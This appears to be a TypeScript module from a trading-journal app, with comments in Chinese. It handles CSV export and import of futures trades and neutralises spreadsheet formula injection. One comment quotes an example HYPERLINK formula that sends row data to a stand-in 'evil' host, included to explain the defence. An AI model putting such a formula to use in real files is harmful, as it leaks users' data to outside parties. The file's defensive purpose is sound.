import type { Trade } from '@/types/trade';
import { computeR, csvR, parseTradeDecimal, parseTradeQuantity, type TradeFormInput } from './tradeForm';
import { parseTradeSide, validTradeDay, validTradePeriod, type ImportIssue, type ImportReport } from './tradeImport';
import { readNoteText } from './noteText';
import { fmtPrice } from './priceFormat';
import { findInstrument } from './instruments';
import { toISODate, today } from './today';

const HEADER = ['Date', 'Symbol', 'Side', 'Entry', 'Exit', 'Qty', 'PnL', 'R', 'Charges', 'Tags',
  'AccountId', 'OpenedAt', 'ClosedAt', 'TradeNotes', 'PnLSource', 'Notes'];

/**
 * 會被試算表當成公式起手式的字元。
 * Excel／Google Sheets／LibreOffice 開啟 CSV 時，只要儲存格以這些字元開頭就會**求值**，
 * 例如 `=HYPERLINK("http://evil/?x="&A1,"click")` 會把同列資料外送。
 * tab／CR 也列入是因為部分版本會先去掉前導空白再判斷。
 */
// 已有單引號的文字再補一層，匯入移除保護字元後仍保有原文。
const FORMULA_LEAD = /^'*[ \u00a0\ufeff]*[=+\-@\t\r\n]/;

/**
 * CSV 注入中和：在公式起手字元前加一個單引號，試算表就會當成純文字。
 *
 * **只用於使用者可自由輸入的文字欄位**（Symbol／Tags／Notes）。數值欄位不可套用——
 * 負損益是 `-123.45`，加了引號會讓整欄在 Excel 變成文字、無法計算，
 * 那等於為了防注入把匯出檔的主要用途弄壞。數值由本檔以 toFixed 產生，字元集只有數字與 `-.`，
 * 本來就沒有注入面。
 */
function neutralizeFormula(value: string): string {
  return FORMULA_LEAD.test(value) ? `'${value}` : value;
}

/**
 * 只移除最外層的公式保護字元，留下原有的單引號。
 */
function denormalizeFormula(value: string): string {
  return value.startsWith("'") && FORMULA_LEAD.test(value.slice(1)) ? value.slice(1) : value;
}

/** 一般標籤沿用分號文字，無法無損拆分的列才附格式標記。 */
function needsTagArray(trade: Trade): boolean {
  return trade.tags.some((tag) => /[;\r\n]/.test(tag) || tag !== tag.trim());
}

function parseTags(value: string, format: string): string[] | null {
  if (!format) return denormalizeFormula(value).split(';').map((tag) => tag.trim()).filter(Boolean);
  if (format !== 'json') return null;
  try {
    const tags: unknown = JSON.parse(value);
    return Array.isArray(tags) && tags.length && tags.every((tag) => typeof tag === 'string' && tag.trim())
      ? tags : null;
  } catch {
    return null;
  }
}

/** CSV 欄位跳脫。 */
function esc(value: string | number): string {
  const s = String(value);
  return /[",\r\n]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s;
}

/**
 * 把日記 notes 的 HTML 轉成可讀純文字，供 CSV 攜出。
 *
 * 截圖是內嵌的 base64 JPEG，單張可達數百 KB——放進 CSV 儲存格既無意義也會讓檔案無法開啟，
 * 因此換成 `[image]` 標記。**刻意留下可見標記而不是靜默丟掉**：使用者拿到的是「備份」，
 * 必須看得出這裡原本有一張圖、需要回原站或 JSON 匯出取得完整內容。
 */
export function notesHtmlToText(html: string | null | undefined): string {
  return readNoteText(html, 'csv');
}

/**
 * 將交易清單轉為 CSV 文字。
 *
 * @param trades 交易清單。
 * @param notesByTradeId 以交易 id（`Trade.id`）為鍵的交易筆記 notes（HTML）；一筆交易一篇，
 *   各自對回自己的筆記。未提供時 Notes 欄留空。
 * @param averageLoss 使用者全部歷史平均虧損（2026-07 R 值算法改版，見 `tradeForm.computeR`）；
 *   `null`（尚無虧損交易）時 R 欄留空，不得除以 0 或編造任何數字。
 *
 * R 是**匯出當下**現算的快照——這對 CSV 是可接受的（本來就是某一刻的備份），
 * 但這個值不會、也不該被存回任何地方；下次匯出用的是屆時的 averageLoss，可能不同。
 */
export function tradesToCsv(
  trades: Trade[],
  notesByTradeId?: ReadonlyMap<string, string>,
  averageLoss: number | null = null,
): string {
  const includeFormat = trades.some(needsTagArray);
  const header = includeFormat ? [...HEADER, 'TagFormat'] : HEADER;
  const rows = trades.map((tr) => {
    const json = includeFormat && needsTagArray(tr);
    const r = computeR(tr.pnl, averageLoss);
    return [
      tr.date,
      neutralizeFormula(tr.sym),
      tr.side,
      fmtPrice(tr.entry),
      fmtPrice(tr.exit),
      tr.qty,
      tr.pnl.toFixed(2),
      csvR(r),
      tr.charges == null ? '' : tr.charges.toFixed(2),
      json ? JSON.stringify(tr.tags) : neutralizeFormula(tr.tags.join('; ')),
      neutralizeFormula(tr.accountId),
      tr.openedAt ?? '',
      tr.closedAt ?? '',
      neutralizeFormula(tr.notes ?? ''),
      tr.pnlSource ?? 'legacy',
      neutralizeFormula(notesHtmlToText(notesByTradeId?.get(tr.id))),
      ...(includeFormat ? [json ? 'json' : ''] : []),
    ];
  });
  return [header, ...rows].map((r) => r.map(esc).join(',')).join('\n');
}

/**
 * 範例 CSV（供「下載範例」；日期以執行期的本月為準）。
 *
 * 代號用 app 實際支援的期貨商品（見 lib/instruments.ts）；Entry／Exit／PnL／Charges
 * 依該商品真實的 pointValue／tickSize／roundTripFee 換算，讓範例本身經得起匯入後對帳。
 */
export function sampleCsv(): string {
  const now = today();
  const iso = (day: number) => toISODate(new Date(now.getFullYear(), now.getMonth(), day));
  const sample = [
    // MNQ（Micro E-mini Nasdaq-100）：pointValue 2、tickSize 0.25 → (19875.50-19850.00)×2×2 口＝102.00。
    [iso(5), 'MNQ', 'Long', '19850.00', '19875.50', '2', '99.32', '', '2.68', 'breakout', '', '', '', 'Held through the open.', 'calculated', ''],
    // MES（Micro E-mini S&P 500）：pointValue 5、tickSize 0.25 → (5320.00-5311.50)×5×1 口＝42.50。
    [iso(8), 'MES', 'Short', '5320.00', '5311.50', '1', '41.16', '', '1.34', 'reversal', '', '', '', '', 'calculated', ''],
  ];
  return [HEADER, ...sample].map((r) => r.map(esc).join(',')).join('\n');
}

/** 逐字辨識 CSV 記錄，欄位內的換行不能開出一筆新交易。保留檔案實際行號。 */
function readRecords(text: string) {
  const records: Array<{ line: number; cells: string[]; malformed: boolean }> = [];
  let cells: string[] = [];
  let field = '';
  let quoted = false;
  let closed = false;
  let malformed = false;
  let line = 1;
  let start = 1;
  const raw = text.replace(/^\uFEFF/, '').replace(/\r\n?/g, '\n');
  for (let i = 0; i <= raw.length; i++) {
    const ch = raw[i];
    if (quoted && ch !== undefined) {
      if (ch === '"') {
        if (raw[i + 1] === '"') { field += '"'; i++; }
        else { quoted = false; closed = true; }
      } else {
        if (ch === '\n') line++;
        field += ch;
      }
    } else if (ch === ',' || ch === '\n' || ch === undefined) {
      cells.push(field);
      field = '';
      closed = false;
      if (ch === ',') continue;
      if (cells.length > 1 || cells[0].trim() || malformed || quoted) {
        records.push({ line: start, cells, malformed: malformed || quoted });
      }
      cells = [];
      malformed = false;
      start = ++line;
    } else if (ch === '"' && !field && !closed) {
      quoted = true;
    } else {
      if (closed || ch === '"') malformed = true;
      field += ch;
    }
  }
  return records;
}

export function parseCsvReport(text: string): ImportReport {
  const [header, ...records] = readRecords(text);
  const report: ImportReport = { rows: [], errors: [] };
  if (!header) return report;
  const index = new Map(header.cells.map((name, i) => [name.trim().toLowerCase(), i]));
  if (header.malformed || index.size !== header.cells.length
    || !['date', 'symbol', 'side', 'entry', 'exit', 'qty'].every((name) => index.has(name))) {
    report.errors.push({ line: header.line, reason: 'header' });
    return report;
  }
  for (const { line, cells, malformed } of records) {
    const error = (reason: ImportIssue) => report.errors.push({ line, reason });
    if (malformed || cells.length !== header.cells.length) { error('row'); continue; }
    const at = (name: string) => (cells[index.get(name) ?? -1] ?? '').trim();
    const date = at('date');
    const raw = denormalizeFormula(at('symbol')).toUpperCase();
    const sym = findInstrument(raw)?.symbol ?? raw;
    const side = parseTradeSide(at('side'));
    const entry = parseTradeDecimal(at('entry'), 8);
    const exit = parseTradeDecimal(at('exit'), 8);
    const qty = parseTradeQuantity(at('qty'));
    const charges = at('charges') ? parseTradeDecimal(at('charges'), 2) : undefined;
    const pnl = at('pnl') ? parseTradeDecimal(at('pnl'), 2) : undefined;
    const origin = at('pnlsource').toLowerCase();
    const openedAt = at('openedat') || undefined;
    const closedAt = at('closedat') || undefined;
    const notes = denormalizeFormula(at('tradenotes'));
    const source = denormalizeFormula(at('accountid'));
    if (!validTradeDay(date)) { error('date'); continue; }
    if (!sym || sym.length > 32) { error('sym'); continue; }
    if (!side) { error('side'); continue; }
    if (!qty) { error('qty'); continue; }
    if (!entry || !exit || entry < 0 || exit < 0) { error('price'); continue; }
    if (charges === null || (charges != null && charges < 0)) { error('charges'); continue; }
    if (pnl === null || (origin && pnl == null)) { error('pnl'); continue; }
    if (origin !== '' && origin !== 'calculated' && origin !== 'provided' && origin !== 'legacy') { error('source'); continue; }
    const pnlSource: Trade['pnlSource'] = origin || 'legacy';
    if (notes.length > 200) { error('notes'); continue; }
    if (!validTradePeriod(openedAt, closedAt)) { error('time'); continue; }
    const tags = parseTags(at('tags'), at('tagformat').toLowerCase());
    if (!tags) { error('tags'); continue; }
    report.rows.push({
      line, source,
      input: {
        sym, side, entry, exit, qty, date, tags,
        ...(pnl != null && { pnl, pnlSource }),
        ...(charges != null && { charges }), ...(openedAt && { openedAt }), ...(closedAt && { closedAt }),
        ...(notes && { notes }),
      },
    });
  }
  return report;
}

/** 純資料呼叫端相容入口。互動畫面使用 parseCsvReport，才能逐列顯示錯誤。 */
export function parseTradesCsv(text: string): TradeFormInput[] {
  return parseCsvReport(text).rows.map(({ input }) => input);
}

/** 觸發瀏覽器下載文字檔。 */
export function downloadTextFile(filename: string, text: string): void {
  const blob = new Blob([text], { type: 'text/csv;charset=utf-8;' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = filename;
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  URL.revokeObjectURL(url);
}
